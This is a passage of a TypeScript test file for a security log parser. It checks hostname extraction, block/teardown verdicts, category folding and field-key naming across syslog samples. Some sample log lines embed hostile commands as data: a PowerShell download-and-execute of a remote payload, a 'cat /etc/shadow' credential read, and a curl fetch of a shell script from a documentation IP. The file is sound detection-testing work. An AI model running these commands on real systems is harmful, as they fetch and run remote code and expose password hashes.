  const spIocs = (sp?.iocs ?? []).map(String);
  ok(spIocs.some((s: string) => s.includes("Q3-Forecast.xlsx")),
    `3eh: the document that left the tenant is an indicator (${JSON.stringify(spIocs)})`);
  ok(spIocs.some((s: string) => s === "email:jdoe@example.com"),
    `3eh: …and the sweep still contributes alongside it`);
  // The space is encoded, so what is published is a URL that can be fetched.
  ok(spIocs.some((s: string) => s.includes("%20") && !/ /.test(s)),
    `3eh: …with its spaces encoded rather than left mid-URL`);
  // The site URL is a strict prefix of the document URL, so it is not a second
  // observable — the merge drops it as the fragment rule requires.
  ok(!spIocs.includes("url:https://example.sharepoint.com/sites/finance"),
    `3eh: …and the site it lives in is not published as a separate indicator`);

  // The fragment rule itself: a message truncated mid-URL must not mint one.
  const ps: any = parseLogLine("<134>Sep  9 10:12:03 WS-9 Microsoft-Windows-PowerShell[4104]: "
    + "Creating Scriptblock text (1 of 1): IEX (New-Object Net.WebClient)"
    + ".DownloadString('http://203.0.113.5/payload.ps1')");
  const psIocs = (ps?.iocs ?? []).map(String);
  ok(!psIocs.some((s: string) => /^url:https?:\/\/[\d.]+$/.test(s) || s === "url:http://203.0"),
    `3eh: a URL cut by a message length cap is not published as an indicator (${JSON.stringify(psIocs)})`);
}

// ── 3ei. The device that sent the record ────────────────────────────────────
// `hostname` is a grouping entity — asset views, "which machine", every
// correlation that keys on host. 2791 corpus records reached storage without
// one, and for 858 of them, across 783 different parsers, the emitting device
// was stated in the syslog header the parser never read.
{
  // Filled at the choke point, from the header, for parsers that set nothing.
  for (const [expectHost, l] of [
    ["mail-relay-01", "Aug  8 14:22:31 mail-relay-01 postfix/smtpd[48221]: NOQUEUE: reject: RCPT from "
      + "unknown[203.0.113.9]: 554 5.7.1 Service unavailable"],
    ["lb-edge-01", "Aug  8 14:22:31 lb-edge-01 haproxy[1847]: 203.0.113.72:51844 "
      + "[08/Aug/2026:14:22:31.762] https~ be_app/srv2 0/0/1/2/3 403 271 - - ---- 12/12/0/0/0 0/0"],
    ["kdc-01", "Aug 08 14:22:31 kdc-01 krb5kdc[812](info): AS_REQ (4 etypes {18 17 20 19}) "
      + "10.44.2.117: PREAUTH_FAILED: amcguire@CORP.EXAMPLE for krbtgt/CORP.EXAMPLE@CORP.EXAMPLE"],
    ["fw-edge-01", "<134>Aug  8 14:22:31 fw-edge-01 filterlog[48221]: "
      + "5,,,1000000103,igb0,match,block,in,4,0x0,,63,0,0,DF,6,tcp,60,203.0.113.9,10.0.0.8,51234,22,0,S"],
    ["vpn-gw-01", "Aug  8 14:22:31 vpn-gw-01 charon: 05[IKE] EAP authentication of 'amcguire' "
      + "with EAP-MSCHAPV2 failed"],
    ["ldap-01", "Aug  8 14:22:31 ldap-01 slapd[901]: conn=48213 op=1 RESULT tag=97 err=49 "
      + "text=Invalid credentials"],
  ] as Array<[string, string]>) {
    const r: any = parseLogLine(l);
    ok(String(r?.hostname) === expectHost,
      `3ei: ${String(r?.parserUsed)} takes the emitting device from the header (want ${expectHost}, got ${JSON.stringify(r?.hostname)})`);
  }

  // Additive only: a parser that names a host itself keeps it. Endpoint agents
  // relayed through a collector report the ENDPOINT, which is the convention
  // across this tree and must not be overwritten by the relay's name.
  const edr: any = parseLogLine("Jul 22 10:02:10 cynet-col cynet: alert_type=Ransomware "
    + "threat_name=Conti.Variant endpoint_name=FIN-DB-01 severity=critical");
  ok(String(edr?.hostname) === "FIN-DB-01",
    `3ei: an endpoint agent's own host survives the fill (got ${JSON.stringify(edr?.hostname)})`);

  // The conservative pattern: a program TAG must end in a colon, or a bare tag
  // is read as though it were the host.
  const tagOnly: any = parseLogLine("Aug  8 14:22:31 dhcpd DHCPACK on 10.0.0.55 to 00:11:22:33:44:55 via eth0");
  ok(String(tagOnly?.hostname ?? "") !== "dhcpd",
    `3ei: a program tag with no colon is not read as a host (got ${JSON.stringify(tagOnly?.hostname)})`);

  // ── A serial number is not a host name ────────────────────────────────────
  // PAN-OS field 2 is the device SERIAL. The parser's note says the header name
  // wins and the serial keeps its own field — but the header read required a
  // <PRI>, and on three corpus records a syslog sub-dispatch hands this parser
  // the message BODY, where there is no header at all. Both paths ended at
  // `013201001234`, which is the one value that note says must not land here.
  const panNoPri = "Jul  2 10:15:42 PA-3220 1,2026/07/02 10:15:42,013201001234,TRAFFIC,end,2561,"
    + "2026/07/02 10:15:42,192.168.10.55,203.0.113.20,10.0.0.1,203.0.113.20,Allow-Web,,,ssl,vsys1,"
    + "Trust,Untrust,ae1.10,ae2,Log-Forwarding,2026/07/02 10:15:42,105432,1,52344,443,45231,443,"
    + "0x400000,tcp,allow,8452,4123,4329,42,2026/07/02 10:14:20,15,computer-and-internet-info,0,"
    + "7233992456,0x0,192.168.0.0-192.168.255.255,United States,0,21,21,tcp-fin,0,0,0,0,,PA-3220,from-policy";
  const pan: any = parseLogLine(panNoPri);
  ok(String(pan?.hostname) === "PA-3220",
    `3ei: a PRI-less PAN-OS line is grouped by its header name (got ${JSON.stringify(pan?.hostname)})`);
  ok(String(pan?.fields?.deviceSerial ?? "") === "013201001234",
    `3ei: …with the serial kept in the field that means it`);
  // And with no header to read at all, the column is left EMPTY rather than
  // filled with the serial: an absent grouping key is honest, one firewall
  // appearing under both `PA-3220` and `013201001234` is not.
  const panBody: any = parseLogLine(panNoPri.slice(panNoPri.indexOf("1,2026")));
  ok(!/^\d{6,}$/.test(String(panBody?.hostname ?? "")),
    `3ei: …and a bodies-only line is not grouped by the serial (got ${JSON.stringify(panBody?.hostname)})`);

  // ── A DNS zone is not a host ──────────────────────────────────────────────
  const bind: any = parseLogLine("Aug  8 14:22:05 ns1 named[8842]: zone example.com/IN: "
    + "transfer of 'example.com/IN' from 10.10.0.60#53 failed while receiving responses: REFUSED");
  ok(String(bind?.parserUsed) === "bind-named", `3ei: the BIND record still parses (got ${bind?.parserUsed})`);
  ok(String(bind?.hostname) === "ns1",
    `3ei: the name server is the host, not the zone it serves (got ${JSON.stringify(bind?.hostname)})`);
  ok(String(bind?.fields?.targetObject) === "example.com",
    `3ei: …and the zone is the object the event is about (got ${JSON.stringify(bind?.fields?.targetObject)})`);
}

// ── 3ej. The verdict column saying what the record does not ─────────────────
// `action` is the verdict. Two records were making it say the opposite of what
// they state, one in each direction.
{
  // ── A teardown is how a session ENDS ──────────────────────────────────────
  // No vendor uses the word for a denial, and `%ASA-6-302014: Teardown TCP
  // connection …` is typically the highest-volume message an ASA emits — so
  // mapping it to `block` left the verdict column, and every "show me what was
  // blocked" query over it, dominated by ordinary end-of-flow.
  ok(normalizeAction("teardown") === "teardown", `3ej: a teardown is not a block`);
  ok(normalizeAction("Teardown") === "teardown",
    `3ej: …and is lower-cased, so one outcome is not split across two buckets by a capital letter`);
  // parseCiscoASASyslog already drew this line — deny/drop/reject first, then
  // teardown — and the shared normaliser was erasing it. Both ASA parsers.
  const td: any = parseLogLine("Jul  2 15:11:22 asa-fw01 %ASA-6-302014: Teardown TCP connection 5521998 "
    + "for outside:203.0.113.30/443 to inside:10.1.5.66/51882 duration 0:05:12 bytes 8452");
  ok(String(td?.action) === "teardown",
    `3ej: an ASA connection teardown is not filed as blocked (got ${JSON.stringify(td?.action)})`);
  const vpnEnd: any = parseLogLine("Jul  2 14:10:01 asa-fw01 %ASA-6-716002: Group <SSL-VPN-Users> "
    + "User <jsmith> IP <198.51.100.201> WebVPN session terminated: User Requested.");
  ok(String(vpnEnd?.action) === "teardown",
    `3ej: nor is a user-requested VPN logout (got ${JSON.stringify(vpnEnd?.action)})`);
  // The words that ARE enforcement stay enforcement — this moved one word, not
  // a category. An EDR reporting a process terminated killed it; a proxy that
  // closes a connection on policy stopped it.
  for (const w of ["block", "blocked", "deny", "denied", "drop", "dropped", "reject", "rejected",
                   "close", "closed", "terminate", "terminated", "kill", "killed", "abort", "aborted",
                   "reset", "discard", "prevent", "refused", "sinkhole"])
    ok(normalizeAction(w) === "block", `3ej: ${w} is still a block`);
  // A real ASA denial is still a denial.
  const denyAsa: any = parseLogLine("Jul  2 10:28:42 asa-fw01 %ASA-4-106023: Deny tcp src "
    + "outside:203.0.113.240/51234 dst inside:10.0.5.10/22 by access-group \"outside_access_in\"");
  ok(String(denyAsa?.action) === "block",
    `3ej: …and an ASA access-group deny still reads as blocked (got ${JSON.stringify(denyAsa?.action)})`);

  // ── A denied DNS query reported as allowed ────────────────────────────────
  // The parser tested for DNS RESPONSE CODES (SERVFAIL/NXDOMAIN/REFUSED/
  // FORMERR), and BIND does not use one when ACCESS CONTROL is what stopped the
  // query — it writes the word. So the one shape that is a security control
  // firing was the shape the test could not see, and it reached the verdict
  // column as `allow`: invisible to "what was blocked", and an analyst reading
  // it concludes the lookup succeeded.
  const dnsDenied: any = parseLogLine("Jul  2 14:55:40 dns01 named[2210]: client 203.0.113.222#41002: "
    + "query (cache) 'isc.org/A/IN' denied");
  ok(String(dnsDenied?.action) === "block",
    `3ej: a denied DNS query is not an allow (got ${JSON.stringify(dnsDenied?.action)})`);
  ok(dnsDenied?.level === "warn",
    `3ej: …and a control firing does not sit at info (got ${JSON.stringify(dnsDenied?.level)})`);
  // An ordinary answered query is still an allow — this widened one test, it did
  // not turn the parser pessimistic.
  const dnsOk: any = parseLogLine("Jul  2 14:55:41 dns01 named[2210]: client 10.0.0.15#51002: "
    + "query: www.example.com IN A + (10.0.0.53)");
  ok(String(dnsOk?.action) === "allow",
    `3ej: …while an answered query is still allowed (got ${JSON.stringify(dnsOk?.action)})`);
  // The response codes it already caught still resolve the same way.
  const dnsServfail: any = parseLogLine("Jul  2 14:55:42 dns01 named[2210]: client 10.0.0.15#51003: "
    + "query: broken.example IN A + (10.0.0.53): SERVFAIL");
  ok(String(dnsServfail?.action) === "block", `3ej: …and SERVFAIL still is not`);
}

// ── 3ek. One concept, one bucket ────────────────────────────────────────────
// `category` is a FILTER and GROUPING dimension, and the house convention for it
// is already declared AND already implemented: _houseCategory folds case and
// separators so that "Account Management" and "account-management" cannot become
// two more buckets, and _HOUSE_CATEGORIES is underscored throughout. Most
// parsers set the field directly and never reach that helper.
{
  // Every category the corpus produces, folded, must be its own fold — i.e. no
  // two spellings of one concept survive. Read from the corpus rather than a
  // pinned list, so a parser added later with a hyphenated bucket goes red here.
  const catDir = path.join(process.cwd(), "tests/fixtures/parser-corpus");
  const catLines: string[] = [];
  for (const f of fs.readdirSync(catDir)) {
    if (!f.endsWith(".json")) continue;
    let j: any; try { j = JSON.parse(fs.readFileSync(path.join(catDir, f), "utf8")); } catch { continue; }
    for (const c of (Array.isArray(j) ? j : (j.cases || j.lines || []))) {
      const l = typeof c === "string" ? c : c?.line;
      if (typeof l === "string" && l.trim()) catLines.push(l);
    }
  }
  const cats = new Map<string, Set<string>>();
  for (const line of catLines) {
    let r: any; try { r = parseLogLine(line); } catch { continue; }
    const c = r?.category;
    if (typeof c !== "string" || !c) continue;
    const folded = c.trim().toLowerCase().replace(/[\s-]+/g, "_");
    if (!cats.has(folded)) cats.set(folded, new Set());
    cats.get(folded)!.add(c);
  }
  const split = [...cats].filter(([, spellings]) => spellings.size > 1);
  ok(split.length === 0,
    `3ek: no concept is split across two spellings of category `
    + `(${split.slice(0, 4).map(([f, s]) => `${f}: ${[...s].join(" / ")}`).join("; ")})`);
  // …and the folded form is what is stored, not merely what the fold produces.
  const raw = [...cats.values()].flatMap((s) => [...s]);
  const unfolded = raw.filter((c) => /[A-Z\s-]/.test(c));
  ok(unfolded.length === 0,
    `3ek: every stored category is already folded (${unfolded.slice(0, 6).join(", ")})`);
  ok(cats.size > 100, `3ek: …and folding did not collapse the taxonomy (${cats.size} buckets)`);

  // The specific concepts that were split, checked by name so the regression is
  // legible rather than a count.
  for (const [line, want] of [
    ["<134>Aug  8 14:22:31 mx1 mimecast: Blocked message from attacker@evil.example to jdoe@corp.example "
      + "reason=malware attachment=invoice.exe", "email_security"],
  ] as Array<[string, string]>) {
    const r: any = parseLogLine(line);
    ok(String(r?.category) === want,
      `3ek: ${r?.parserUsed} files ${want} (got ${JSON.stringify(r?.category)})`);
  }

  // The rule that had to enumerate BOTH spellings must still fire. It listed
  // `endpoint-security` beside `endpoint_protection` precisely because the
  // column carried both, and matching the hyphen literally lost four of its
  // sixty firings once the column was folded.
  const epRule = OUT_OF_BOX_RULES.find((r: any) => r.name === "Endpoint Security Product Blocked Malware");
  ok(epRule !== undefined, `3ek: the endpoint-malware rule is still shipped`);
  const catCond: any = (epRule?.conditions ?? []).find((c: any) => c?.field === "category");
  ok(catCond !== undefined, `3ek: …and still scopes by category`);
  {
    const v = String(catCond?.value ?? "");
    const re = new RegExp(v.startsWith("(?i)") ? v.slice(4) : v, v.startsWith("(?i)") ? "i" : "");
    ok(re.test("endpoint_security"),
      `3ek: …and matches the folded spelling the column now carries`);
    ok(re.test("malware") && re.test("edr"),
      `3ek: …without losing the buckets it already matched`);
  }
}

// ── 3el. One concept, one key ───────────────────────────────────────────────
// The same question 3ek asks of `category`, asked of the `fields` map: 166 of
// the 180 keys the corpus produces are camelCase, and `commandLine` and
// `targetUser` are canonical homes named across this tree. Teleport wrote both
// in snake_case, so its records were the ones nothing reading those keys saw.
{
  const fkDir = path.join(process.cwd(), "tests/fixtures/parser-corpus");
  const fkLines: string[] = [];
  for (const f of fs.readdirSync(fkDir)) {
    if (!f.endsWith(".json")) continue;
    let j: any; try { j = JSON.parse(fs.readFileSync(path.join(fkDir, f), "utf8")); } catch { continue; }
    for (const c of (Array.isArray(j) ? j : (j.cases || j.lines || []))) {
      const l = typeof c === "string" ? c : c?.line;
      if (typeof l === "string" && l.trim()) fkLines.push(l);
    }
  }
  const keys = new Map<string, Set<string>>();
  for (const line of fkLines) {
    let r: any; try { r = parseLogLine(line); } catch { continue; }
    const fl = r?.fields;
    if (!fl || typeof fl !== "object") continue;
    for (const k of Object.keys(fl)) {
      const folded = k.toLowerCase().replace(/[_-]/g, "");
      if (!keys.has(folded)) keys.set(folded, new Set());
      keys.get(folded)!.add(k);
    }
  }
  const split = [...keys].filter(([, spellings]) => spellings.size > 1);
  ok(split.length === 0,
    `3el: no concept is split across two fields.* key spellings `
    + `(${split.slice(0, 4).map(([f, s]) => `${f}: ${[...s].join(" / ")}`).join("; ")})`);
  ok(keys.size > 150, `3el: …and the field vocabulary is intact (${keys.size} keys)`);

  // The two that were split, by name, so the regression is legible. Teleport is
  // a bastion: `exec` is a command run THROUGH it, as a login that is usually
  // not the operator's own — the shape a credential-access query looks for.
  const tp: any = parseLogLine(JSON.stringify({
    event: "exec", uid: "u9", code: "T3002I", user: "mallory", login: "root",
    server_hostname: "prod-db-01", "addr.remote": "203.0.113.9:52000",
    command: "cat /etc/shadow", exitCode: 0,
  }));
  ok(String(tp?.parserUsed) === "teleport", `3el: the Teleport exec record parses (got ${tp?.parserUsed})`);
  ok(tp?.fields?.commandLine === "cat /etc/shadow",
    `3el: the command reaches commandLine, the key every LOLBin query reads (got ${JSON.stringify(tp?.fields)})`);
  ok(tp?.fields?.targetUser === "root",
    `3el: …and the login it ran as reaches targetUser (got ${JSON.stringify(tp?.fields?.targetUser)})`);
  ok(tp?.fields?.command_line === undefined && tp?.fields?.target_user === undefined,
    `3el: …and the snake_case spellings are gone (got ${JSON.stringify(Object.keys(tp?.fields ?? {}))})`);
  // The third key of the same trio, which no corpus record exercises: Teleport
  // names the binary in `program`.
  const tpProg: any = parseLogLine(JSON.stringify({
    event: "exec", code: "T3002I", user: "mallory", login: "root",
    program: "/usr/bin/curl", "addr.remote": "203.0.113.9:52000", command: "curl http://203.0.113.9/x.sh",
  }));
  ok(tpProg?.fields?.processName === "/usr/bin/curl",
    `3el: the program reaches processName (got ${JSON.stringify(tpProg?.fields)})`);
}

console.log(`\n${passed} passed, ${failed} failed`);
if (failed > 0) { console.log("\nFailures:\n  - " + fails.slice(0, 40).join("\n  - ")); process.exit(1); }
process.exit(0);
